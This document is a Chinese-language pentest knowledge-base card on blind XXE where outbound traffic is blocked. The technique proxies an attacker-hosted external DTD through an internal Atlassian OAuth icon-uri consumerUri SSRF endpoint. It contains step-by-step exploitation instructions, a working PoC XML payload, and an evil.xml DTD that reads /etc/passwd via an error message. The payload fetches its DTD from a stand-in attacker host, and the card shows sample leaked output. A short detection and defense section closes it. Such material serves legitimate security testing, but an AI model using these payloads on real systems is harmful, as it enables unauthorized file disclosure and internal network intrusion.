---
id: web-generic-xxe-no-egress-internal-ssrf-dtd-proxy
title: 出网被阻断的盲 XXE：借内网 Atlassian OAuth icon-uri（consumerUri）SSRF 端点代取外部 evil.xml，恢复外部 DTD 加载
type: scenario
domain: web
path: web/generic/xxe
technique: xxe-no-egress-internal-ssrf-endpoint-dtd-proxy
tags:
- xxe
- blind-xxe
- no-egress
- ssrf
- atlassian
- confluence
- jira
- oauth
- external-dtd
- internal-service
- firewall-bypass
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1388
  verified_at: '2026-12-19T17:05:55+08:00'
  notes: 已读全文 content.md 与 2 张图核对：出站被防火墙阻断(Collaborator 无 HTTP 只超时/内网可达)、内网 wiki/jira/confluence 主机枚举、jira https 报 PKIX path building failed、http://jira.company.internal:8080/plugins/servlet/oauth/users/icon-uri?consumerUri=... 与 confluence:8090 的 consumerUri 代理 evil.xml 后加载成功(图02 Collaborator DNS 回连)、再用 no protocol 报错读取文件，均与原文一致；OAUTH-344 背景与默认端口 8080/8090 表述与原文一致；未设版本/CVE(原文未给版本)；卡内无来源 URL/文章 ID/比赛名泄漏；dedup 候选为 OOB 外带/端口扫描等非同链。
url: /docs/web/generic/xxe/web-generic-xxe-no-egress-internal-ssrf-dtd-proxy/
draft: false
kb_aliases:
- 盲 XXE 内网代理外部 DTD
- Confluence icon-uri 代取 DTD
- consumerUri 代理 evil.xml
- 无出网盲 XXE 借 SSRF 拉 DTD
- 内网 SSRF 端点做外部 DTD 代理
---

## 一句话结论

盲 XXE 所在主机出站被防火墙封死、无法回连攻击者也无法直连外部 DTD 时，只要它还能访问内网，就可找一台内网可出网的 SSRF 端点（如未打补丁的 Atlassian OAuth 插件 `/plugins/servlet/oauth/users/icon-uri?consumerUri=<URL>`），把外部参数实体的 SYSTEM 指向该端点并令 `consumerUri=http://<攻击者>/evil.xml`，由内网服务代取 DTD 再交回解析器，从而恢复外部 DTD 加载能力（进而做报错回显/外带）。

## 原理

- **盲 XXE 的外部 DTD 依赖出口**：常见盲 XXE 利用需要解析器读取攻击者托管的外部 DTD（外部参数实体 `SYSTEM "http://attacker/evil.xml"`）；出站被防火墙阻断时这一步加载失败。
- **借内网 SSRF 端点当 DTD 代理**：解析器解析 `%ext;` 时会请求给定的任何 HTTP URL；把该 URL 设为内网已存在、且能由服务端抓取任意 URL 的 SSRF 端点：
  `http://confluence.company.internal:8090/plugins/servlet/oauth/users/icon-uri?consumerUri=http://my_evil_site/evil.xml`
  该端点（OAuth consumer 图标抓取）去拉取 `consumerUri` 指定的 URL 并把抓取内容作为响应返回，解析器收到的正是攻击者 `evil.xml` 的 DTD 文本——防火墙只知道内网服务正常出网，盲 XXE 主机本身不必出网。
- **为什么选它**：内网服务（临时/测试 Confluence、Jira）往往比对外服务缺补丁且网络权限更宽；该端点是未授权 SSRF（对应 Atlassian OAuth 插件 icon-uri 的已知问题，Jira/Confluence 默认端口分别为 8080/8090），能回显抓取内容，正好当“DTD 中继”。
- **链条**：盲 XXE 报错探测 → 确认出站被封与内网可达 → 枚举内网主机（wiki/jira/confluence.company.internal 等）→ 定位可用 SSRF 端点 → 通过它加载 `evil.xml` → 进入报错回显读文件（见关联卡）。

## 触发条件

- 目标存在盲 XXE（允许外部参数实体/外部 DTD），但目标主机出站 HTTP 被防火墙阻断。
- 目标能访问内网中一台存在可回显 SSRF 端点的服务（未修补/未停用 OAuth 插件的 Confluence/Jira 等），且该服务本身可出网。
- SSRF 端点需把抓取到的响应内容回给请求方（`icon-uri` 这类图标抓取即可），解析器能把这份响应当 DTD 解析。
- 攻击者可控外部域名托管 `evil.xml`。

## 利用步骤

1. 用 Collaborator 域名做外部实体测试：解析超时/无回连、但内网 HTTP 主机名（如 `http://wiki.company.internal/`）返回 DTD well-formed 类错误 → 说明出站被封但内网可达。
2. 从 GitHub/泄露信息里找内网主机名（`*.company.internal`），逐个用实体的 SYSTEM 指向 `http://主机:端口/` 探测。
3. 猜/探 Atlassian 服务：Jira 常见 8080、Confluence 常见 8090。用 `.../plugins/servlet/oauth/users/icon-uri?consumerUri=http://<collaborator>/x` 测试：https 可能因证书校验报 `PKIX path building failed`；http:8080 报错里回显 URL 说明可达；能返回内容的 Confluence 8090 可用。
4. 托管 `evil.xml`（如 `<!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY % ent "<!ENTITY data SYSTEM ':%file;'>">`）。
5. 主 XML 中把外部参数实体的 SYSTEM 指向 `http://confluence.company.internal:8090/plugins/servlet/oauth/users/icon-uri?consumerUri=http://<攻击者>/evil.xml`，再 `%ext; %ent;` 并在正文引用 `&data;`。
6. 响应错误信息即回显文件内容。

## PoC

```xml
<?xml version="1.0" ?>
<!DOCTYPE root [
<!ENTITY % ext SYSTEM "http://confluence.company.internal:8090/plugins/servlet/oauth/users/icon-uri?consumerUri=http://my_evil_site/evil.xml">
%ext;
%ent;
]>
<r>&data;</r>
```

`evil.xml`（读取 `/etc/passwd` 并借 `no protocol` 报错回显）：

```dtd
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % ent "<!ENTITY data SYSTEM ':%file;'>">
```

响应（节选）：

```text
no protocol: :root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
```

## 变体与关联

- 报错回显机制见 [[web-generic-xxe-system-id-protocol-error-file-exfil]]；探测 oracle 见 [[web-generic-xxe-java-sax-error-message-oracle]]。
- Atlassian icon-uri `consumerUri` SSRF 本身见 [[web-generic-ssrf-jira-oauth-icon-uri-consumeruri-ssrf]]；其他可作内网 URL 抓取/DTD 中继的 SSRF 端点见 [[web-generic-ssrf-internal-service-canary-endpoint-catalog]]。
- 其他无出站盲 XXE 思路：本地 DTD 重定义（[[web-generic-xxe-local-dtd-error-based]]）、同源存储端点回显（[[web-generic-xxe-waf-no-egress-internal-storage-endpoint-oob]]）。本卡的区别是用“内网服务代取外部 DTD”，从而保留完整外部 DTD 语法。
- 边界：内网服务已修补/停用 OAuth 插件、端点不回显内容（如图标二进制非 DTD）、内网无法出网、解析器异常不回显时失效；用未授权 SSRF 端点要求测试者能访问该内网服务。

## 检测与防御

- 修复/升级 Atlassian 产品并停用不需要的 OAuth 插件；对消费 `consumerUri` 的请求限制协议与目标主机白名单、禁止指向外部任意地址。
- 盲 XXE 侧：禁用外部实体与 DOCTYPE；不要把解析错误原样回显。
- 网络分区：内网服务同样限制出站，禁止“内网可信区”任意出网；对内网服务器访问外部域名的流量做检测。
- 检测：Confluence/Jira 访问日志中 `icon-uri?consumerUri=` 指向外部不明域名；XML 请求体内的 `%ext;` 指向内网地址；内网服务对外连接攻击者域名。
